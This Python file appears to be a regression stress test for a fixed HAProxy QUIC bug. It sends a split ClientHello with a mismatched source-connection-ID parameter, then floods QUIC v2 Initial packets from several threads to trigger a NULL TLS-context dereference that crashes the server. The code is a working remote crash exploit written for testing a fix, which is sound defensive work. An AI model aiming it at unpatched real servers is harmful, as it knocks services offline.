#!/usr/bin/env python3
# SPDX-License-Identifier: GPL-2.0-or-later

"""Stress reproducer for the QUIC negotiated-version NULL TLS context.

Before the fix, quic_transport_params_store() recorded the version
advertised by the client in qc->negotiated_version (src/quic_tp.c:758).
When the initial_source_connection_id transport parameter did not match the
client SCID, it then killed the connection (src/quic_tp.c:845) before
qc_conn_finalize() had run and allocated qc->nictx
(src/quic_tls.c:1256).  A following Initial packet whose version is the
negotiated one made qc_select_tls_ctx() return qc->nictx, i.e. NULL
(include/haproxy/quic_tls.h:816), and qc_do_rm_hp() dereferenced it
(src/quic_rx.c:98).

The ClientHello is split in two Initial packets so that the quic connection
is created with the original version before the second part triggers the
transport parameter parsing.  Initial packets with the negotiated version
and the same ODCID/source address are then flooded: they are found through
quic_derive_cid() even though the server CID is unknown.

This is a stress reproducer: the v2 packet must be drained by
quic_lstnr_dghdlr() after the TLS callback set the negotiated version and
killed the connection, but before qc_idle_timer_task() releases it.  A
successful run does not prove that the bug is absent.

Prints "READY", then "RESULT OK" (or "RESULT <reason>").
"""
import argparse
import errno
import os
import struct
import sys
import threading
import time

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)),
                                "qclient"))

from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric.x25519 import X25519PrivateKey

from qclient import QClient, client_hello, tp_encode
from qcrypto import initial_keys, protect_long, varint

QUIC_V1 = 1
QUIC_V2 = 0x6b3343cf

# Header without payload: first byte, version, DCID len+value, SCID len+value,
# token length, packet length, PN (4 bytes) and AEAD tag.
INITIAL_HDR_LEN = 1 + 4 + 1 + 8 + 1 + 8 + 1 + 2 + 4 + 16
# PING frame followed by padding to reach the 1200-byte Initial minimum.
PROBE_PAYLOAD = b"\x01" + b"\x00" * (1200 - INITIAL_HDR_LEN - 1)


def crypto_frame(offset, data):
    return b"\x06" + varint(offset) + varint(len(data)) + data


def negver_tps(wrong_iscid):
    # version_information: chosen version v1, then the other versions.  A
    # server receiving client parameters selects one of the other versions,
    # here QUIC v2.
    version_information = struct.pack(">II", QUIC_V1, QUIC_V2)
    return [
        (0x0f, wrong_iscid),
        (0x11, version_information),
        (0x01, varint(30000)),
        (0x03, varint(1500)),
        (0x04, varint(1 << 20)),
        (0x05, varint(1 << 18)),
        (0x06, varint(1 << 18)),
        (0x07, varint(1 << 18)),
        (0x08, varint(100)),
        (0x09, varint(100)),
    ]


def attempt(c, args):
    c.dcid = os.urandom(8)
    c.scid = os.urandom(8)
    c.ck_init, c.sk_init = initial_keys(c.dcid)
    c.pn[0] = 0

    priv = X25519PrivateKey.generate()
    pub = priv.public_key().public_bytes(serialization.Encoding.Raw,
                                         serialization.PublicFormat.Raw)
    wrong_iscid = bytes(b ^ 0xff for b in c.scid)
    ch = client_hello(pub, c.scid, tp=tp_encode(negver_tps(wrong_iscid)))

    # First part: create the connection with original version v1, without
    # completing the ClientHello (hence without parsing the transport
    # parameters).
    split = len(ch) // 2
    c.send_long(0, crypto_frame(0, ch[:split]), pad_to=1200)
    time.sleep(args.part1_delay)

    # Second part: complete the ClientHello and trigger the version
    # recording and the connection kill.
    c.send_long(0, crypto_frame(split, ch[split:]), pad_to=1200)

    # Initial packets for the negotiated version, with the same ODCID and
    # source address.  They use the v1 keys but the header version is v2:
    # the crash happens while selecting the TLS context, before the header
    # protection mask is used.  Flood for a short while: a burst sent back
    # to back with the ClientHello is drained before the TLS tasklet runs
    # and cannot race with the kill.
    pn = 2
    deadline = time.monotonic() + args.flood
    while time.monotonic() < deadline:
        pkt = protect_long(c.ck_init, 0, c.dcid, c.scid, pn,
                           PROBE_PAYLOAD, version=QUIC_V2)
        try:
            c.sock.sendto(pkt, c.addr)
        except OSError as e:
            if e.errno in (errno.EAGAIN, errno.EWOULDBLOCK, errno.ENOBUFS):
                time.sleep(0.0005)
            else:
                raise
        pn += 1


def worker(addr, args, stop, errors, lock, attempts):
    c = None
    try:
        # Blocking sends: the stress loop may outrun the loopback receiver.
        c = QClient(addr, timeout=None)
        while not stop.is_set():
            attempt(c, args)
            with lock:
                attempts[0] += 1
    except Exception as e:
        with lock:
            errors.append("%s: %s" % (type(e).__name__, e))
    finally:
        if c:
            c.sock.close()


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--addr", required=True)
    ap.add_argument("--port", type=int, required=True)
    ap.add_argument("--duration", type=float, default=5.0)
    ap.add_argument("--workers", type=int, default=4)
    ap.add_argument("--flood", type=float, default=0.005)
    ap.add_argument("--part1-delay", type=float, default=0.002)
    args = ap.parse_args()

    stop = threading.Event()
    errors = []
    lock = threading.Lock()
    attempts = [0]
    threads = [threading.Thread(target=worker,
                                args=((args.addr, args.port), args, stop,
                                      errors, lock, attempts),
                                daemon=True)
               for _ in range(args.workers)]

    print("READY", flush=True)
    for t in threads:
        t.start()

    time.sleep(args.duration)
    stop.set()
    for t in threads:
        t.join(timeout=2.0)

    if errors:
        print("RESULT %s after %d attempts" % (errors[0], attempts[0]), flush=True)
        return 0
    print("RESULT OK (%d attempts)" % attempts[0], flush=True)
    return 0


if __name__ == "__main__":
    sys.exit(main())
